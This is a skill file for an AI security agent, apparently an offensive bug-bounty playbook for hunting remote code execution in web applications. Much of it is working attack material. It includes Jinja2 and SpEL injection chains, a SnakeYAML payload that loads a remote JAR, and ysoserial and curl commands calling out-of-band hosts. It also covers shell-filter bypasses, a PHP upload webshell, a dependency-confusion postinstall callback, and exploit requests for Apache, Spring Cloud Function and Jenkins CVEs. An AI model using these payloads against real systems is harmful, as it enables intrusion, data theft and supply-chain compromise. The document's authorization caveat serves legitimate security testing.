---
name: hunt-rce
description: 'Hunts remote code execution (RCE) on web applications and APIs — anywhere
  user input reaches an execution layer: template engines, shell commands, YAML/XML/object
  deserializers, file-path operations, package resolution, and editable config fields.
  Covers OS command injection ($IFS/{cat,/etc/passwd}/encoding bypasses), template injection →
  RCE (Jinja2/Twig/Freemarker/Velocity/Nomad/SpEL {{7*7}}), deserialization gadgets (SnakeYAML
  ScriptEngineManager, Ruby Gem::Installer, .NET ViewState/ysoserial.net, Python pickle, PHP
  phar), unrestricted upload → webshell, dependency confusion, args4j @-file read (Jenkins
  CVE-2024-23897), Apache CVE-2021-41773/42013 cgi traversal, Spring Cloud Function SpEL
  CVE-2022-22963, and mandatory out-of-band (OOB) blind-RCE confirmation. Use when testing an
  exec/render/import/upload endpoint, an admin/management console, a YAML/XML parser, or a
  deserialization sink, or escalating another primitive to code execution. Activates for
  {{7*7}}, SnakeYAML, ysoserial, /functionRouter, jenkins-cli, interactsh, and Runtime.exec.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- RCE
- command-injection
- web-application
- template-injection
- deserialization
- file-upload
- dependency-confusion
- out-of-band
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1059
- OWASP-A03
- CWE-94
- CWE-77
- CWE-78
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059
- T1505.003
owasp:
- A03:2021-Injection
related_skills:
- hunt-lfi
- hunt-ssrf
- hunt-ssti
---
# Hunt: Remote Code Execution (RCE)

## When to Use

Use this skill when the target has any endpoint that runs user-controlled input through an
execution layer — template engines, shell commands, YAML/XML/object deserializers, file paths
used in operations, package resolution, or editable configuration. RCE is the highest-payout
class because it grants direct execution on target infrastructure: the blast radius is the
host, not a single user, and the proof (shell output, OOB callback) is unambiguous.

Every admin/management console, template/preview endpoint, upload processor, deserialization
sink, and dependency resolver is a candidate. Priority targets:

- **Enterprise server products** (GitHub Enterprise Server, self-hosted GitLab) — low-priv
  console roles that touch root-running daemons (syslog-ng, collectd, nomad).
- **Supply chain / package registries** — dependency confusion against npm/PyPI/gem internals.
- **Cloud-native infrastructure** — exposed Kubernetes API servers, ingress-nginx annotations,
  misconfigured CI/CD.
- **Admin/management consoles** — template injection in free-form config fields reaching root.

**Authorization:** RCE testing executes code on the target. Only proceed under an explicit,
written engagement scope, use the least-impactful proof (`id`/`whoami`/OOB DNS, never a
destructive payload), and never pivot, persist, or touch data beyond what the scope permits.

## Prerequisites

- An out-of-band (OOB) listener you control: **Burp Collaborator**, `interactsh-client`, or a
  canarytoken. Mandatory — blind RCE in backend processors is common.
- `ysoserial` (Java) and `ysoserial.net` (.NET ViewState/BinaryFormatter) for deserialization.
- The Synacktiv-style stack fingerprint: know whether you face PHP, Java, Node, Ruby, .NET, or
  Go — it dictates which gadget and which exec primitive apply.
- A listener/file host for upload-webshell and RFI-style payloads.

## The OOB Gate (read first — non-negotiable)

**Never claim RCE from "the payload was accepted" or a 500 error.** Assert RCE only when you
observe code you injected actually executing. This is the grounding discipline.

**NOT confirmation:**
- A 500 / stack trace after a payload — the parser choked, it did not necessarily execute.
- `{{7*7}}` reflected literally as `{{7*7}}` — no evaluation occurred.
- A delayed response alone — could be parsing cost, not a spawned process.

**IS confirmation:**
- Math evaluated: `{{7*7}}` → `49` returned in the response, log, or callback.
- Command output you control: `id` / `whoami` / `hostname` reflected back.
- A DNS/HTTP callback to your unique Collaborator subdomain from inside the payload
  (`curl http://$(id|base64).<collab>/`) — the only proof for blind/no-output sinks.

**Workflow:** sub-tag the callback per sink so a hit identifies which field fired → send →
wait 30–120s → poll the listener → claim RCE **only** after evaluated math, controlled command
output, or a confirmed callback. Otherwise retract.

## Workflow

### Step 1 — Map the execution contexts
Before any payload, find everywhere user input touches an execution layer. High-signal paths
and headers:
```
/management-console/*  /admin/settings/*  /api/v*/exec  /api/v*/run
/webhook/*  /_internal/*  /import?url=  /render?template=  /preview?format=
X-Powered-By: Express        # Node — npm dependency surface
Content-Type: application/yaml  # SnakeYAML / Psych deserialization
X-Runtime: Ruby              # Rails ActiveStorage, REXML
X-GitHub-Enterprise-Version  # nomad / collectd / syslog-ng config injection
```
Grep JS bundles for `eval(`, `new Function(`, `child_process.spawn`, `fetch('/api/exec'...)`.

### Step 2 — Template injection in every config / render field
Submit a polyglot, look for `49` (or an OOB hit for blind):
```
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}            # Jinja2/Twig/Freemarker/Velocity/Thymeleaf
{{config}}  {{'7'*7}}
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}  # Jinja2
{{ runscript "id" }}                            # Nomad (Go text/template)
{% for x in range(1) %}{{ lipsum.__globals__.os.popen('id').read() }}{% endfor %}  # blind/filtered
```

### Step 3 — Deserialization (YAML / XML / object)
```yaml
# SnakeYAML (Java) — fetches and runs an attacker JAR
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[ !!java.net.URL ["http://OOB-HOST/exploit.jar"] ]]
]
# Ruby YAML
--- !ruby/object:Gem::Installer
i: x
```
```bash
# .NET ViewState (unencrypted __VIEWSTATE + recovered machineKey)
ysoserial.net -p ViewState -g TypeConfuseDelegate -c "id" --validationkey=<key> --generator=<gen>
# Java gadget chains
java -jar ysoserial.jar CommonsCollections5 'curl http://OOB-HOST/' | base64
```

### Step 4 — OS command injection
```bash
; id            | id            `id`           $(id)            # base operators
cat${IFS}/etc/passwd          {cat,/etc/passwd}                # space filtered
$'\x63\x61\x74' /etc/passwd   $(printf '\x63\x61\x74') /etc/passwd  # hex-encoded 'cat'
# newline injection when ; is blocked:
%0acurl%20http://OOB-HOST/%0a
```

### Step 5 — Upload → webshell
Image magic-bytes + script body + traversal filename to escape the upload dir into web-root:
```
filename="../../../public/shell.php"     # content: GIF89a;<?php system($_GET['c']); ?>
GET /shell.php?c=id                       # handler runs it regardless of extension policy
```

### Step 6 — Dependency confusion
```bash
grep -r '"name"' node_modules/ | grep '@internal\|@company\|@private'
npm view @target-company/internal-package version 2>/dev/null   # unregistered on public = squat it
# publish a higher version with a postinstall that calls back to interactsh; a hit from the
# target's CI egress IP confirms execution on build infra
```

### Step 7 — Known unauthenticated primitives
```bash
# Apache 2.4.49/2.4.50 cgi traversal → RCE (CVE-2021-41773 / 42013)
curl --path-as-is -X POST -d "echo Content-Type: text/plain; echo; id" \
  "http://$TARGET/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
# Spring Cloud Function SpEL (CVE-2022-22963)
curl -X POST http://$TARGET:8080/functionRouter -H "Content-Type: text/plain" \
  -H 'spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})' \
  --data "x"
# Jenkins args4j @-file read (CVE-2024-23897) — arbitrary file read → secret.key → cred decrypt
curl -sLO http://$TARGET:8080/jnlpJars/jenkins-cli.jar
java -jar jenkins-cli.jar -s http://$TARGET:8080/ -http connect-node @/etc/passwd
```

### Step 8 — Blind confirmation, always
```bash
curl "http://$(id | base64).YOUR-INTERACTSH-URL/"
nslookup $(whoami).<collab>
```

### Step 9 — Chain privileges
A low-severity misconfig (editor role, path traversal, SSRF) plus an exec gadget equals
Critical. Always ask "what can I reach from here?" — see the chain reference below.

## Payload / Bypass Reference

| Filter | Bypass |
|--------|--------|
| Shell metachars `; \| & $()` | `cat${IFS}/etc/passwd`, `{cat,/etc/passwd}`, hex `$'\x63\x61\x74'`, newline injection |
| WAF on `exec`/`system`/`popen` (Ruby) | `send(:system,"id")`, `method(:exec).call("id")`, ``Kernel.send(:`,"id")`` |
| `!!java.*` blocked (YAML) | `!!com.sun.rowset.JdbcRowSetImpl` with `dataSourceName: ldap://OOB/a` |
| `{{ }}` sanitized on output | blind DNS callback: `{{ lipsum.__globals__.os.popen('nslookup $(id).<collab>').read() }}` |
| Template `49`-detection filtered | use `${7*7}` / `*{7*7}` / `#{7*7}` per engine; or OOB-only payload |
| npm `@company/*` scope monitored | unscoped internal names (`internal-utils`) — public registry serves first |
| Path-traversal filter on upload | `..%2F`, `%2e%2e%2f`, `....//`, double-encode `%252e%252e%252f` |

Source-review grep patterns:
```bash
grep -rn "exec\|system\|popen\|spawn\|eval\|subprocess" --include="*.rb" .
grep -rn "Runtime.exec\|ProcessBuilder\|ScriptEngine" --include="*.java" .
grep -rn "yaml\.load\b\|YAML\.load\b\|new Yaml()" .   # unsafe loaders
```

Chain reference (the bytes get there + the bytes get interpreted):
- **SSRF → IMDSv1 → IAM role → `aws lambda invoke`** — backend RCE (Capital One shape).
- **SQLi → Postgres `COPY ... FROM PROGRAM 'curl|bash'`** — OS RCE as the DB user.
- **Upload + traversal filename + MIME mis-serving** — webshell in web-root.
- **Prototype pollution (`lodash.merge` CVE-2019-10744) → `child_process.spawn`** — Node RCE.
- **Unencrypted ViewState + recovered machineKey → ysoserial.net** — IIS worker RCE (ToolShell).
- **XXE + PHP `expect://`** — direct RCE on legacy PHP.

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates Critical from "could lead to RCE":

1. **What can the attacker do now?** Demonstrate one: `id`/`whoami` output captured, a DNS/HTTP
   callback from the target to your host, a file written, or `/etc/passwd` read. "Might be able
   to" and a 500 error fail this gate.
2. **What does the victim lose?** Name the crown jewels: source exfiltration, credential theft
   (DB / API / cloud IAM), lateral movement, supply-chain compromise of downstream users.
   Generic "attacker gains RCE" is insufficient.
3. **Reproducible in 10 minutes from scratch?** Ideally a Burp request + a payload file + a
   listener. If it needs a race or ephemeral state, document the exact conditions — a triager
   who can't reproduce on the first attempt downgrades or closes the report.

## Key Concepts

| Term | Definition |
|------|-----------|
| **SSTI** | Server-Side Template Injection — user input evaluated by a template engine → RCE |
| **Deserialization gadget** | A class chain whose construction during `unserialize`/`load` triggers code exec |
| **Dependency confusion** | Publishing a public package that shadows an internal name the build resolves |
| **Filter-chain / ViewState / phar** | Primitives that smuggle attacker bytes into an exec or deserialize sink |
| **Blind RCE** | Code runs but produces no visible output — confirmed only via OOB callback |
| **OOB confirmation** | A DNS/HTTP callback you control proving the injected code executed |

## Tools & Systems

- **Burp Collaborator / interactsh** — OOB DNS+HTTP listeners; the only reliable blind-RCE proof
- **ysoserial / ysoserial.net** — Java and .NET deserialization gadget-chain payloads
- **php_filter_chain_generator (Synacktiv)** — PHP file-read → RCE (see hunt-lfi)
- **kubectl / curl** — exposed Kubernetes API and known-CVE probes
- **ffuf** — admin/management interface and parameter discovery

## Common Pitfalls

- **Calling a 500 "RCE."** A crashed parser is not execution. Require evaluated math, command
  output, or an OOB callback (see the OOB Gate).
- **Stopping at `{{7*7}}`=49.** Math eval proves SSTI; push to `os.popen('id')` or a sandbox
  escape to show real impact before claiming Critical.
- **Assuming `expect://` / `data://` / RFI are available.** They need specific PHP config —
  confirm, don't assume.
- **Ignoring blind sinks.** Most backend processors return no output — without an OOB listener
  you will miss the highest-value bugs.
- **"Could lead to RCE."** A file-write with no execution path, or a sandboxed eval that can't
  reach `os`, is not RCE — demonstrate the chain end-to-end or downgrade the severity yourself.

## Related Skills & Chains

- **hunt-lfi** — `php://filter` iconv filter-chain (Synacktiv) converts a file-read into
  arbitrary PHP execution with no upload; log/phar poisoning are parallel LFI→RCE paths.
- **hunt-ssti** — template engines reaching `eval`/`os.system` are RCE behind a render call; the
  Jinja2/SpEL fingerprints here feed it.
- **hunt-ssrf** — when the exec primitive is internal-only (Jenkins script console, internal
  Redis), gate it through SSRF: `gopher://redis:6379` cron write → RCE.
- Pairs with Hannibal's dork `params_rce` category: dorks surface candidate
  exec/import/render parameters; this skill confirms and exploits them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
